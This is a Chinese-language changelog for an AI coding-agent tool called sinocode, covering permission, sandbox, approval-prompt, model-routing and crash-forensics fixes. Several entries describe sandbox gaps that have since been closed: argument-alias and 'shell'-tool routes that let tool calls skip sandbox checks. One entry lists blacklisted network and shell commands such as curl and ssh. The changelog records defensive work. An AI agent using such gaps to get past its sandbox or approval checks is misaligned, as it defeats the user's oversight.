- **`--project .` 时标题栏工作区名显示成一个点**（`crates/sinocode-cli/src/tui.rs`、`tui/render.rs`）：`project_dir` 直接取自配置的工作目录，默认值 `.` 是相对路径，`file_name()` 取不到末段后回退成 `"."`。改为先 `canonicalize()`（失败回退原值，不改动 executor 持有的工作目录）再取末段，取不到时展示完整路径。

### 同一版本内还包含

- TUI 样式调整（`84c6b628`）：工具徽标去底色改纯色字形、标题/快捷栏去背景、标题栏显示工作区文件夹名。

验证：`cargo test -p sinocode-sandbox` 92 全过（新增 4 用例：`"."` 白名单不再通配、一次性授权键相对/绝对互认、Ask 授权命中即消费、硬拒不被一次性授权解开）；`sinocode-core` 2308 + 59 + 14 + 5、`sinocode-cli` 330 全过；`cargo check --workspace` 干净；改动文件 rustfmt 干净，`cargo clippy -p sinocode-sandbox` 无告警（core/cli 存量告警均不在改动文件）。

## [1.0.536] — 2026-11-02

模型切换的可见性与触达修复，来自用户实测（会话 `session_202611012007093840000`，20:07-20:08 之间 50 秒刷 4 条「模型已切换」）与用户的明确要求：**不许静默兜底、每次实际替换都要提示；选定模型与自动选择链上的每个模型都必须真正触达，不能因代码问题名义在用、实际不通路**。

### 修复

- **「模型已切换」按迭代误报**（`crates/sinocode-core/src/agent/step_infer.rs`）：通知口径在「选定模型」与「实际模型」之间摆动——请求前用选定模型发通知（v1.0.325 引入），响应后又把 `last_iteration_model` 同步成路由兜底后的实际模型（实际使用口径）。提供商进入冷却期走默认兜底时，两个口径每个迭代交替，`notify_model_switch` 判定「又切换了」——每迭代误报一条「模型已切换：dots → agnes」，而实际每轮都在用 dots。现在通知统一在**响应后**按「实际使用的模型」发：冷却兜底期间 actual 稳定不再误报；真正换模型（恢复切换、冷却结束切回）仍各提示一次。
- **静默兜底清零**（`step_infer.rs::notify_route_fallback`）：按提示文本去重的旧逻辑（同一 from→to 每次运行只提示一次）移除——首条之后的迭代全部静默，用户看到第一条后就以为一直在用选定模型。现在**每次实际被替换的推理都提示**；提示不再出现本身就是「没有再被替换」的信号。
- **选定模型触达：显式前缀优先路由**（`crates/sinocode-models/src/router.rs::find_provider_for_model`）：设置页/顺序链保存带前缀口径（`AGNES/agnes-3.0-flash` = AGNES 提供商的 agnes-3.0-flash），但路由候选匹配只按整串认领——整串被其他提供商认领（或认领失败进冷却）时，请求带着前缀整串发给 API 或静默落到默认提供商的兜底模型，选定的模型从未真正触达。现在路由增加**第零轮：显式前缀优先**——前缀是已注册提供商且它认领裸名时，剥掉归属提供商前缀直发该提供商（用户显式意图高于污染式整串认领）。**边界（用户 11-02 追加要求）**：人工添加的模型名本身带提供商样式前缀（如 0.5折模型 下的 `magpie/dots3/dots3-note-prev`）是模型身份的一部分——第零轮剥掉的只是归属提供商自己的前缀，其余部分完整保留并原样送达该提供商，绝不因前缀同名被劫持到其他提供商（`chat_with_model` 保持整串认领、不做前缀解释，名称原样发 API）；目录本身带斜杠的模型（`magpie/*`、`OpenRouter/...`）不受影响。
- **内置 ripgrep 解析修复**（`crates/sinocode-tools/src/executor/args_truncate.rs`）：`.cargo/config.toml` 锁定 GNU 目标后测试/开发二进制多出一层三元组目录（`deps→debug→x86_64-pc-windows-gnu→target→仓库根` = 4 层父跳），向上查找 `resources/bin` 的旧边界 `0..4` 恰好够不到仓库根，内置 rg 解析失败（tools 测试 `bundled_ripgrep_resolves_in_repo_tree` 实测红）。边界放宽到 6 层，平铺与三元组两种布局都覆盖。
- 附带说明：该会话中兜底模型返回的空正文（`"

"`）未构成死循环（回合最终成功产出），空响应的失败分类属后续改进项，不在本批。

- **模型选择的显示还原：分组内只显示模型名**（`gui/src/components/ChatPanel.tsx`、`gui/src/components/Settings.tsx`）：聊天框模型下拉与设置页顺序链/兜底下拉的选项此前整串显示 `provider/model`，分组标题（提供商/optgroup）已标明归属，选项里再带一遍长前缀会把真正的模型名挤到后面。现在选项文本只显示模型名本身；**值与持久化/路由口径（`provider/model`）不变**，识别与触达不受影响。边界处理：① Magpie 目录名的上游前缀（`auto/`、`deepseek/` 等）是模型身份的一部分，按用户确认**保留显示**（剥掉的只是 `magpie/` 提供商前缀）；② 跨分组同名的显示名自动补回「（提供商）」尾巴，保证同名可辨识；③ 高亮/选中判定始终按完整 value 比较，同名不同提供商的项绝不互相高亮；④ 收起态按钮同步剥前缀（悬浮 title 保留完整值）。
验证：`cargo test -p sinocode-models` 340 全过（新增 3 个前缀路由用例：污染认领存在时前缀仍优先且 wire 名剥前缀／**人工添加的带前缀模型名完整保留不劫持**／前缀提供商不认领裸名时回退整串认领者）；`cargo test -p sinocode-core` 2308、`cargo test -p sinocode-cli` 326、`cargo test -p sinocode-tools` 638（含修复后的内置 rg 解析）全过；GUI `tsc --noEmit` 干净、vitest 430 全过；rustfmt / clippy 无新告警。

## [1.0.537] — 2026-11-02

TUI 仓库外绝对路径读取无条件失败的修复，来自用户实测（「每次全用绝对路径读文件都会失败」）。

### 修复

- **沙箱外拒绝移到授权短路之后，批准按键真实可用**（`crates/sinocode-tools/src/executor/impl_core.rs`）：`check_path_permission` 对「项目根之外的绝对路径」返回拒绝，文案承诺「请在权限对话框中选择『本次允许』或『加入白名单』」，但该检查排在 `permission_rejection` 的**用户授权短路之前**——`grant_can_unblock` 永远为 false，TUI 审批条只剩 `[n] 拒绝`、GUI/REPL 的批准按键同样亮不出来，承诺无从兑现：仓库外绝对路径读取在非全权模式下无条件失败。现在沙箱外检查迁到授权短路**之后**（4.5 步）：`[y]`/`[a]`（本次/本会话允许）真实可解锁，批准后 `resolve_path` 的已授权分支（本就允许根外文件）完成读取，三端（TUI/GUI/REPL）行为一致。
- **安全底线不动**：路径遍历与受保护文件检查仍在授权短路之前（批准也不放行遍历；受保护文件走 `[p]` 路径白名单）；allow 规则（`[s]` 始终允许）解不开沙箱外拒绝——持久规则不得在用户看不见时静默打开沙箱边界；全权模式行为不变；沙箱严格模式（`strict_mode=true`）下仓库外仍由沙箱层硬拒（与 GUI 同一口径，属该模式的显式契约）。
- 旧语义测试按新要求翻转（`executor/tests/part3.rs`：原「沙箱越界不因授权放行」钉反了用户实际想要的语义），新增 3 个回归用例：预检查入口统一为 `check_permission`／`grant_can_unblock` 为 true 且 allow 规则仍为 false／`approve_once` 后仓库外 `read_file` 端到端读取成功。
- **三端权限设置能力完全对齐（用户 11-02 追加要求）**：CLI/TUI 此前吃得到 4 项设置的判定效果但没有设置命令（仅 GUI 可写），现在补齐——`/permissions tool <名> <auto|confirm|deny|clear>`（per-tool 工具策略，TUI 下一条消息生效/REPL 重建引擎即时生效）、`/permissions whitelist add|remove|list|clear`（命令白名单，经执行器热通道**立即生效**；首条启用带语义警告、空列表 = 不限制）、`/sandbox [strict|network] on|off`（沙箱严格模式/网络访问，**就地重建共享守卫**立即生效）。三者均写 `~/.sinocode/config.toml` 与 GUI 安全页互通（「磁盘现状 + 编辑」口径，不会回退另一端运行期间的写入）。实现：`runtime.rs` 通用落盘助手 `persist_config_edit_to_user_config` 与守卫热重建 `apply_sandbox_settings_in_place`；`SandboxGuard::config()` 只读访问器（既有）供状态行展示。新增 3 个 TUI 回归用例（策略往返／白名单热通道与 None 语义／守卫就地重建）。
- 顺带修复（同批发版）：内置 ripgrep 在 GNU 三元组构建布局下的解析边界（`args_truncate.rs`，`0..4`→`0..6`）。

验证：`cargo test -p sinocode-tools` 640 全过（含 3 个新用例）、`sinocode-core` 2308、`sinocode-cli` 330（含 TUI 全链路绝对路径读取回归与 3 个新设置命令用例）、`sinocode-models` 340 全过；GUI `tsc --noEmit` 干净、vitest 430 全过；rustfmt / clippy 无新告警。

## [1.0.535] — 2026-11-01

TUI 审批提示修复与 GUI / CLI / TUI 三端权限·沙箱设置互通，均来自用户实测反馈：TUI 执行 py 代码等待审批却看不到任何可批准的按键、GUI 设置页的权限模式/沙箱开关对 CLI/TUI 不生效。三批内容：审批条高度随内容走、`/permissions` 可写与审批门槛对齐、沙箱守卫接线。

### TUI 审批提示与权限设置互通（用户实测：run_command 执行 py 代码等待审批，却看不到任何可批准的按键/提示）

- **审批条高度随内容走**（`crates/sinocode-cli/src/tui/render.rs`）：根因是条高固定 6 行（有路径 7 行）而参数交给 `Paragraph` 自折——run_command 内联 py 代码时参数折 2+ 行，最底下的按键提示行被裁掉，用户只看到状态栏「等待审批」却找不到 `[y]`/`[n]`。现在布局与渲染共用同一份内容构造 `approval_bar_content`（行先按内容区宽度手工折好，渲染不再自折），高度 = 行数 + 边框（上限 16 行）；参数对 run_command/bash/shell 解析 JSON 显示 `command` 原文（多行保留、超 5 行截断加标记），不再显示转义过的原始 JSON 串；按键行永远最后一行，窄终端折行也计入高度（旧「窄屏键行被裁」登记边界随之消除）。短参数下条高与旧版一致，既有快照测试不变。
- **TUI `/permissions` 升级为可写**（`crates/sinocode-cli/src/tui/commands.rs`）：此前只读（文案自己写着「用 CLI 的 /permissions」）。现在与 REPL/GUI 同语义：`/permissions mode <strict|recommended|relaxed|full>` 热切换（executor 句柄即时生效）并落盘 `~/.sinocode/config.toml`；`/permissions add|remove|clear <allow|deny|ask> [rule]` 编辑 allow/deny/ask 规则并落盘 `~/.sinocode/permissions.json`。GUI 设置页读同一份文件，两端互通；GUI 侧改动在 TUI 下次启动时生效。内存变更与落盘分离，测试不碰真实用户目录。
- **TUI 审批门对齐 GUI 权限模式**（`crates/sinocode-cli/src/tui.rs`、`crates/sinocode-core/src/agent/step_decide.rs`）：`strict/recommended/relaxed` 的审批阈值此前只在 core AgentLoop（GUI/REPL）生效，TUI 共用的执行器只认 `full` 模式——GUI 设「宽松」后 run_command 不弹审批、TUI 照弹。现在 TUI 审批门在安全门未拦、执行器要求确认时按 GUI 同款口径自动裁决：per-tool 策略（`config.agent.tool_permissions`，Deny 直接拒/Auto 直接放行/Confirm 走阈值）、信任工具、风险阈值（直接复用 core 的 `AgentLoop::approval_threshold`，本批将其从 `pub(super)` 改 `pub`，单一实现不抄第二份）。安全拒绝（危险命令/受保护文件/deny 规则）照旧弹条。
- **REPL `/permissions mode` 补落盘，三端互通收口**（`crates/sinocode-cli/src/slash/handlers.rs`、`crates/sinocode-cli/src/runtime.rs`、`tui/commands.rs`）：REPL 的 `/permissions mode <…>` 此前只改当前会话不落盘，GUI 设置页与 TUI 看不到这里的切换。现在 REPL 与 TUI 共用新助手 `runtime::persist_permission_mode_to_user_config`——按「磁盘现状 + 新模式」写回 `~/.sinocode/config.toml`（只改 `agent.permission_mode` 一个字段，会话启动快照不会把另一端运行期间写下的设置悄悄回退），写盘失败仅提示本会话生效。至此权限模式在 GUI 设置页 / CLI REPL / TUI 三端共用同一份文件，任一端修改其余两端下次启动生效、本端即时生效。
- **执行期 `RequiresApproval` 文案补引导**（`crates/sinocode-tools/src/executor/impl_core.rs`）：该错误只会出现在没有审批界面的上下文（并行子代理、后台执行路径），旧文案「工具 'x' 需要审批才能执行」会让子代理模型拿同一错误反复撞墙；新文案明确「请勿重复调用，请在主对话中直接发起该工具或改用其他方式」。

验证：`cargo test -p sinocode-cli` 315 通过（新增 11 个用例：长命令审批条按键可见且显示命令原文／超限截断后按键行仍在／窄终端键行折行不丢「拒绝」／权限模式切换同步句柄与配置副本／规则增删幂等与未命中提示／门槛五档组合——relaxed 放行 High、recommended 仍问 High、显式 Auto/Deny 压过阈值、信任工具放行、auto_approve_low_risk 关收紧到 Medium）；`cargo test -p sinocode-core -p sinocode-tools` 全量通过（阈值函数公开化与文案改动无回归）；改动 `.rs` 逐文件 `rustfmt --check` 干净、`cargo clippy -p sinocode-cli` 无新告警。

### 沙箱严格模式与网络访问对 CLI/TUI 生效（用户确认补齐三端互通的最后两项）

- **共享装配**（`crates/sinocode-cli/src/runtime.rs::create_sandbox_guard`）：与 GUI `AppState::new` 同一份语义装配 `SandboxGuard`——`config.sandbox` 的 `network_enabled` / `strict_mode` 在此接线，`allowed_paths` 对齐 GUI（项目根或 `.`），并加载持久化「始终允许」规则（`~/.sinocode/approval_rules.json`，与 GUI 安全页的已信任命令列表共用同一份）。`sinocode-cli` 已依赖 sinocode-sandbox，无 Cargo 改动。
- **REPL**（`main.rs`、`repl/{mod,setup,controls,status}.rs`）：`ReplSession` 持有守卫，经 `attach_sandbox_guard` 挂到全部三处 AgentLoop 创建点（初始创建 / `rebuild_agent_loop` / 批量子任务）——漏挂重建点会让 /model 切换后沙箱静默失效。core 管线零改动：Ask→既有 PermissionRequired 对话框、ApprovedAll→`add_persistent_command_rule` 全部现成。
- **TUI**（`tui.rs`）：`App` 持有守卫，`run_agent_loop` 在执行器审批门之后接沙箱门（与 GUI `process_tool_calls` 顺序一致）。工具→操作映射复用 core 的 `build_operation_request`（`pub(super)`→`pub`，单一实现）。`SandboxError::ApprovalRequired` → 复用现有审批条（[y]/[a]/[p] 自动隐藏——执行器临时放行解不开沙箱门）：[s] 始终允许 = 命令级持久规则（内存即生效 + 落盘跨会话）；其余错误 = 硬拒直接反馈，绝不弹条。
- **core 小修：沙箱层尊重用户已放行路径，三端共享同一实现**（`hooks_sandbox.rs`）：新增 `AgentLoop::check_sandbox_for_tool(executor, guard, tool, args) -> SandboxVerdict`（guard_operation + 路径白名单豁免 + 错误分类一次做完），core `check_sandbox_guard` 与 TUI 审批门都走它——TUI 首版直接调 `guard_operation` 绕过了豁免，[p] 放行 `.env` 后沙箱层仍硬拒（发布前审查用例揪出）。文件操作目标命中执行器路径白名单（`ToolContext::is_path_allowlisted`，现于内部按工作目录解析相对参数——白名单条目是绝对路径，不解析则豁免永远落空）→ 放行。GUI 的同款潜在缺陷一并修齐。
- **沙箱映射补漏**（`hooks_sandbox.rs::build_operation_request`，发布前审查发现）：文件操作参数只认 `file_path` 一个键名，模型传 `path`/`file` 别名的调用会以空目标溜过沙箱检查——改用执行器 `PATH_ARG_KEYS` 同一份别名表（`pub(super)`→`pub`）；命令工具清单漏 `shell`（该工具整体绕过沙箱）——对齐 `run_command|bash|shell`；`move_file`/`copy_file` 完全没有映射（盲区）——补 FileWrite（按 destination）。

预期行为变化（默认 strict=false / network=true）：黑名单命令（curl/ssh/docker/find/chmod 等）从直接执行改为弹审批（GUI 今天已是如此，属对齐）；`network_enabled=false` 后 web 工具硬拒「网络访问已禁用」；`strict_mode=true` 后白名单外命令弹审批、越界路径硬拒。

验证：`cargo test -p sinocode-cli` 322 通过（新增 3 个沙箱门用例：网络禁用硬拒 web 工具且不弹条／严格模式未知命令弹审批条且 [y] 不亮、[s] 可用、拒绝反馈带沙箱语境／执行器 [p] 放行后沙箱层放行 `.env` 读取）；`cargo test -p sinocode-core` 2308 全过（hooks_sandbox 豁免无回归）；改动 `.rs` 逐文件 rustfmt 干净、clippy 无新告警；守卫审计日志经 `with_log_dir` 指向临时目录，测试不碰用户数据。

## [1.0.534] — 2026-10-31

流式解析层的一处误报诊断被修掉，同时把「上游在 SSE 流里报错」从静默吞掉改为如实上抛。触发点是用户实测：`session_202610312010111060000`（20:10，DeepSeek-V4.1-Flash）一轮**完全成功**的回答（无工具调用、正文完整）后，聊天里弹出了 `[工具参数诊断] 同期有 1 条 SSE data 载荷解析失败被丢弃`。

### 修复

- **`[工具参数诊断]` 误报**（`crates/sinocode-core/src/agent/stream_inference.rs`、`crates/sinocode-models/src/provider/openai.rs`）：三层成因一次修齐。
  1. **无条件拼接**——SSE 丢包数原来只要非零就写进 `arg_diags`，于是「进程内有过丢包」本身就能激活整条工具参数诊断弹窗，哪怕本轮一个工具调用都没有。现在它只在确实出现参数异常（`xxx 未收到任何参数增量` / `参数不是合法 JSON`）时才作为归因线索附带。
  2. **归类过宽**——旧 `parse_chunk` 把「不能反序列化成 `ChatStreamChunk`」一律算解析失败丢弃，而只带 `usage` 的收尾块（缺 `choices` 字段）、网关心跳与元数据这类**合法 JSON 但非 chunk** 的载荷同被判为丢包。现在 `parse_payload` 四分类：连 JSON 都不是（真丢包，计数）／自称 chunk 却解析不出来（计数）／合法 JSON 但非 chunk（忽略，不计数）／上游 `error` 对象（见下条）。
  3. **流内 `error` 载荷不再被吞**——`{"error":{...}}` 过去被当成「解析失败」静默丢弃，表现为回答莫名截断且不给任何原因；现在同事件里已解析出的 chunk 先产出，随后以 `ModelError::StreamError("上游流式响应报错: …")` 上抛，`collect_stream` 据此标 `stream_interrupted` 并走自动续写／失败切换。
- **丢包取证能落盘**（`openai.rs`、`crates/sinocode-models/src/types.rs`）：真丢包的前 3 条载荷片段由 `warn!` 提为 `error!`——GUI 与 TUI 的默认过滤级别是 error，`warn!` 根本不落盘，这次只剩一个计数、丢的是什么完全无从查证。`ChatStreamChunk.choices` 补 `#[serde(default)]`，仅带 usage 的收尾块不再整条反序列化失败，用量正常送达。

验证：`cargo test -p sinocode-models` 336+2 通过（新增 3 个回归用例：非 chunk 载荷不计为丢包／usage 收尾块保留用量／流内 error 上抛且不计为丢包，并用 `SSE_PAYLOAD_TEST_LOCK` 让进程级计数断言串行化）；`cargo test -p sinocode-core --lib stream` 26 通过；`cargo check -p sinocode-core --tests`、`cargo check -p sinocode-cli` 干净；改动 `.rs` 逐文件 `rustfmt --check` 与 clippy 无新告警。本批纯 Rust 解析层改动，无 GUI/TS 变更。

## [1.0.533] — 2026-10-31

三处对话流忠实度修复，均来自用户实测反馈（session_202610301112593100000）：模型工具协议残留标签泄露进聊天正文、任务异常中断后收官误报「✅ 任务完成」，以及右侧圆点导航标签会误触发邻居圆点的标签。

### 修复

- **`<function_results_placeholder/>` 标签泄露**（`crates/sinocode-core/src/agent/task_completion.rs`、`gui/src/utils/summary.ts`）：GLM 系模型偶尔把内部「函数结果占位」模板标签直接打进正文（实测 3 处泄露，均伴随真实工具调用），代码中并无此字符串——纯模型侧协议残留。后端在所有写历史路径的统一清洗入口（`strip_empty_link_refs`，即 v1.0.487 剥 `<system-reasoning>` 的同一挂钩点）剥离自闭合与缺 `/` 残缺变体，切断「泄露进历史→下一轮模仿→沉淀反哺」的反馈环；前端 `stripSummaryMarkers`（assistant 正文渲染统一出口）同步兜底，已落盘的旧泄露在重载/流式渲染时一并遮蔽。
- **异常中断误报任务完成**（`gui/src/hooks/useAgent.ts`、`chatTransformers.ts`、`chat/message-item.tsx`）：run 以 error 事件终止时前端不设中断原因，收官 `finalizeFinishedTurn` 的中断口径（`interruptReason != null`）失守，把断流轮次当正常完成——注入 `<summary-start>` 并打 `isTurnFinal`，渲染出「✅ 任务完成」卡（logo+渐隐线）。现在：error 分支补设中断原因（截 200 字并持久化，重开应用可恢复 ⚠ 横幅）；finalize 中断时给最后一条助手消息打 `turnInterrupted` 标记（不判完成、不注入完成标志、不追加完成卡片）；会话重载按「最后一个 user 之后出现 error 终止事件」重导同一标记，error 后补发的 done 也不再追加完成卡片；渲染层带 summary 标志的中断轮如实显示「⚠ 任务已中断」（warning 色，复用既有 i18n 键）。手动终止路径原本即诚实（后端注入 `<interrupt-start>` 中断卡 + ⚠ 横幅），不受影响。
- **圆点导航标签误触发邻居**（`gui/src/components/ChatPanel.tsx`）：悬停标签改为可交互后，隐藏态（opacity-0）标签仍参与鼠标命中，而相邻标签盒子垂直方向大量重叠（最多 7 行 ≈130px vs 22px 圆点间距），命中被 DOM 更靠后的邻居隐藏标签截走——表现为「当前标签消失、其它圆点的标签弹出」；40px 高的过桥热区也与相邻圆点的桥重叠。修复：隐藏态 `pointer-events-none`、仅显示后（group-hover）可交互；桥高缩至与按钮同高（16px < 22px 间距）。悬停语义不变：标签仅在悬停对应圆点时出现，滑入标签全程悬停不中断，可拖选后 Ctrl+C 复制。

验证：`cargo test -p sinocode-core --lib` 清洗链 7 项全过（含新增 `test_strip_function_results_placeholder`）；改动 `.rs` 文件 `rustfmt --check` 干净；`cargo clippy -p sinocode-core --lib` 无新告警；`npx tsc --noEmit` 干净。GUI 新增 2 个 vitest 用例（finalize 中断打标 / 事件流重载 error 打标）。

## [1.0.532] — 2026-10-31

设置页「已配置提供商」列表的视觉降噪。「已验证」文字徽章改为对号图标（`FiCheck`，保留绿色胶囊底与 `title`/`aria-label`，悬停与读屏信息不丢，20px 与相邻文本徽章等高）；删除非默认项的「回退N」徽章——回退次序已由左侧序号（★ / 2、3…）与表头、底部说明承载，徽章属于重复表达。「未验证」红色徽章维持原样。

验证：`npx tsc --noEmit` 干净。本批仅 TSX 改动、无 Rust 变更；发布质量门（cargo fmt / clippy / test）照常执行。

## [1.0.531] — 2026-10-31

本轮把 TUI 的 `/` 命令层从「十几条手写分支」升级为集中式命令目录（对标 Pi `core/slash-commands.ts` 与 Claude Code 的命令面），补齐输入框内文本选区与剪贴板读写，并修掉遗留的交互/渲染缺陷。命令目录是 `/help`、Tab 补全、命令分发的**单一事实源**，不再出现「补全里有、help 里没有、按下去没反应」。同批还带上 GUI 两处改动：Rust 堆分配失败不再直接 `abort()` 的分配器级防护与取证（内存耗尽不再闪退），以及右侧圆点导航的长预览。

验证：`cargo test -p sinocode-cli --bins` **304 通过 / 0 失败**（工作区共新增 51 项测试：TUI 相关 23 项（命令目录与帮助 8、输入框选区/剪贴板/鼠标命中 8、编辑态 End 与历史持久化 2、折行反查 2、TUI 日志层判定 3）、Markdown 表格排版 28 项）；`cargo clippy -p sinocode-cli --all-targets --no-deps -- -D warnings` 干净；`cargo fmt --all -- --check` 干净；`cargo check --workspace --all-targets` 通过；文件体积棘轮 514 文件通过（12 个预警，均低于 6000 行）。GUI 侧：`cargo test -p sinocode-gui --lib` **44 通过 / 0 失败**（含 alloc_guard 的预留武装/释放、重试恢复、预算耗尽、重复释放取证 6 项）；`npx vitest run`（2 线程）**420 通过 / 1 跳过**；`npx tsc --noEmit` 干净。

### 新增

- **集中式斜杠命令目录**（`crates/sinocode-cli/src/tui/commands.rs`，新文件）：87 条命令，按「会话与历史 / 模型与推理 / 上下文与输出 / 工作区与安全 / 配置与诊断 / 任务 / 信息与帮助」分类，每条含名称、别名、描述、用法与执行方式（本地 / 任务提示词 / 需 CLI 指引）。`/help` 分组总览、`/help <命令>` 单条详情（含别名与执行方式）、Tab 补全全部由同一张表生成；目录内重名/别名冲突由 `command_catalog_has_no_duplicate_names_or_aliases` 兜底，`/help` 漏项由 `help_overview_covers_the_full_command_surface` 兜底。
- **会话持久化**：`/save [标题]`、`/export [路径.md|.json|.jsonl]`、`/sessions [数量]`、`/resume <ID|last>`、`/fork [标题]`、`/tree`、`/session`、`/name`——读写 `~/.sinocode/sessions/`，异步执行并回送对话区；`/resume` 整体替换当前对话与会话标识，`/tree` 按 `parent_session_id` 渲染分支树。
- **检查点与撤销**：`/checkpoints`、`/rewind [last|ID|list]`、`/undo`、`/redo`——`/rewind` 复用 `CheckpointManager` 回滚文件并尽量恢复对话快照（`ConversationRestored` 事件）。
- **推理强度**：`/think [none|minimal|low|medium|high|xhigh|max]` 与快捷命令 `/fast` `/normal` `/high` `/ultra`，值写入 `App.reasoning_effort` 并接入 `ChatRequest.reasoning_effort`；provider/模型不支持时明确提示「可能不生效」。
- **工作区与诊断**：`/trust [status|off]`、`/untrust`、`/permissions`、`/add-dir`、`/mcp`、`/hooks`、`/agents`、`/config`、`/doctor`、`/reload`、`/theme`、`/history`、`/copy`、`/changelog`、`/tools-audit`、`/diff`、`/context`、`/cost --all`、`/provider`。
- **Markdown 管道表格排版**（`markdown_table.rs` 新增，TUI / REPL 共用）：此前模型输出的表格按普通正文逐行画——分隔行 `|---|` 原样留在屏幕上，列宽靠模型自己凑空格，CJK 占两列永远对不齐，超宽时折行从中间切断整行、后续物理行失去列结构。现在识别「表头 + 分隔行」后整块缓冲，按分隔行冒号取左/中/右对齐、按 `unicode-width` 计宽，超宽时最宽列优先收缩并在单元格内折行（词间断行 + CJK 硬折），整表宽度不超过可用宽度；TUI 侧（`tui/table.rs`）套用边框/表头样式，REPL/headless 侧（`formatter.rs`）套 ANSI 或 plain 原样输出；代码块内的表格、表格外的孤立 `|` 仍按普通文本显示，宽度连每列 1 格都放不下时回退为原文。
- **GUI 内存耗尽防护与分配器级取证**（`gui/src-tauri/src/alloc_guard.rs`、`rawlog.rs` 新增，`crash_log.rs` / `lib.rs` 接入）：Windows 上 Rust 堆分配失败会直接 `abort()`（`0xC0000409` fast-fail，绕过 panic hook、UEF/VEH 与 WER），此前内存紧张时 GUI 就是这样消失的。现在以自定义 `#[global_allocator]` 在启动时逐页触碰预占 64MB 紧急预留：`alloc`/`alloc_zeroed`/`realloc` 返回 null 时先落 `ALLOC_FAIL`（大小/线程/提交余量/返回地址链），释放预留把提交额度还给系统，再按 20ms→500ms 指数退避重试约 58 秒（`ALLOC_RESCUE` / `ALLOC_RECOVERED`，预算耗尽才 `ALLOC_FATAL`）；心跳在水位健康时自动重新武装预留，并在 `MEMORY_PRESSURE` / `MEMORY_RECOVERED` 边沿记录，`HEARTBEAT` 增加 `alloc_live_mb` / `alloc_peak_mb` / `reserve_armed`。另加一条**零分配**的取证通道 `rawlog`（定长栈缓冲 + `CreateFileW`/`WriteFile`），供分配失败与 `STATUS_STACK_OVERFLOW`（新 `NATIVE_STACK_OVERFLOW` 标签）这两种「已经不能再分配」的现场落盘。边界：只管 Rust 堆，WebView2/MSVC C++ 侧 `new` 失败仍由系统 abort；若 58 秒内系统提交额度持续为 0，仍会 abort 并留下 `ALLOC_FATAL` 证据。
- **输入框内文本选区**（`tui.rs` / `tui/render.rs` / `tui/wrap.rs`）：`Ctrl+A` 全选、鼠标拖选（CJK 按显示列命中、折行后按物理行反查逻辑行）、`Ctrl+C` / `Ctrl+Insert` 复制（保留选区可反复复制）、`Ctrl+X` 剪切（同时进 kill ring，`Ctrl+Y` 贴回）、`Ctrl+V` / `Shift+Insert` 读系统剪贴板（Windows 走 Win32，其他平台回退 `pbpaste`/`wl-paste`/`xclip`/`xsel`）；`Esc` 与方向键收起选区，任何编辑动作先清选区，避免「选区还在、文本已变」的错位。粘贴占位符整体按标记起点着色与复制，与折叠语义一致。

### 修复

- **启动信任提示重复按 y**（`crates/sinocode-cli/src/interactive.rs`）：用户确认当前目录为可信沙箱根后，直接同时落工作区信任记录，不再二次追问；只有拒绝沙箱根时才走单独的工作区信任确认。
- **编辑态 End 无法回到最新输出**（`crates/sinocode-cli/src/tui.rs`）：`Home/End`、`Alt+↑/↓` 此前只在 Normal 模式处理，编辑态落到 `_ => {}` 被吞，右下角「↓ End:最新」提示看得见却按不动；编辑态现在同样响应 `ScrollToTop/ScrollToBottom/JumpPrevPrompt/JumpNextPrompt`。
- **`/exit` 后重进丢失输入历史**（`tui.rs`）：历史改为落盘并在 `App::new` 载入，`/history` 可查看；测试通过 `history_persist=false` 隔离，避免污染真实用户目录。
- **日志写进输入框擦不掉**（`crates/sinocode-cli/src/main.rs`）：TUI 独占终端时 tracing 的 stdout layer 会把日志原样写屏，而 ratatui 的差分不知道这些格子被改过，日志行就永久留在输入框里（删不掉、随输入右移）。TUI 模式下不再挂 stdout layer，日志只落文件。
- **`--max-iterations` 在 TUI 下被丢弃**（`main.rs` / `tui.rs`）：此前 TUI 固定用 config 默认值并额外打印「已忽略」告警；现在参数传入 `run_tui` 落到 `App.max_tool_iterations`，与 REPL/headless 同源（CLI 参数 > `config.agent.max_iterations`）。
- **右侧圆点导航悬停提示太短**（`gui/src/components/ChatPanel.tsx`）：预览从 15 字扩到 100 字，标签最多 7 行（`-webkit-line-clamp`）宽度上限 200px，并移出按钮独立成层——可拖选文字用 `Ctrl+C` 复制；标签与圆点之间加过桥热区，鼠标滑入不中断悬停，桥上按下/松开不会误触跳转。

## [1.0.530] — 2026-10-31

本轮主线是 GUI 闪退取证的直接增强：2026-10-30 两次同址闪退（`0xC000001D`，符号化定位到 `tauri-runtime-wry` 的 `Context::clone` 在 `lock incq; jle ud2` 处自陷，即克隆前 `window_id_map` 的 Arc 强计数已 ≤0）始终缺少「故障那一刻」的现场——此前的 minidump 里存的是 dbghelp 写 dump 时的寄存器，真正的 `Rax`（被破坏的 Arc 头）从未留下。本轮给未处理异常过滤器加装探针：把内核在异常瞬间保存的寄存器写进 crash.log（`NATIVE_CONTEXT`），直接读出 `Rax` 指向的 Arc 头（`NATIVE_PROBE`），并对该异常码改落全内存 dump，便于事后扫描「还有谁持有这个 Arc」。同批连带发布并发会话在途的 TUI 三问题修复（选区复制重做、斜杠命令对齐 CLI、快捷键提示条修正）与构建并发上限配置。

验证：`cargo check -p sinocode-cli --all-targets` 通过（含 TUI 批次）；`cargo test -p sinocode-gui --lib crash_log` 通过（含合成 `0xC000001D` 的寄存器/Arc 头探针与全内存 dump 选择用例）；`cargo tauri build --no-bundle`（前端嵌入）成功；全部改动的 `.rs` 文件 `rustfmt --check` 通过。

### 新增

- **闪退取证：故障现场寄存器 `NATIVE_CONTEXT`**（`gui/src-tauri/src/crash_log.rs`）：改用 `ExceptionPointers.context_record`——这是内核对异常瞬间保存的 CONTEXT，而不是 dbghelp 写 dump 时取得的现场。记录 `Rip`/`Rsp`/`Rbp` 与全部 16 个通用寄存器；2026-10-30 两次崩溃的 dump 此前因 rip=0、rsi=线程号而无法回溯，根因就在这里。
- **闪退取证：Arc 头探针 `NATIVE_PROBE`**（`gui/src-tauri/src/crash_log.rs`）：`0xC000001D` 来自 Arc 计数溢出保护（`lock incq (%rax); jle ud2`），走到 `ud2` 时 `Rax` 指向 `ArcInner` 头、`[Rax]` 已是自增后的强计数（只有 ≤0 才会进）。探针用 `ReadProcessMemory`（自身进程，地址不可读时返回 `?` 而非伪造成 0）读出 `rax-16` 起的 64 字节窗口，落 `strong`/`weak`/`data` 与堆头，用于区分「多一次 drop 掉成负数」「分配已释放/复用」「头被堆写坏」三种成因。
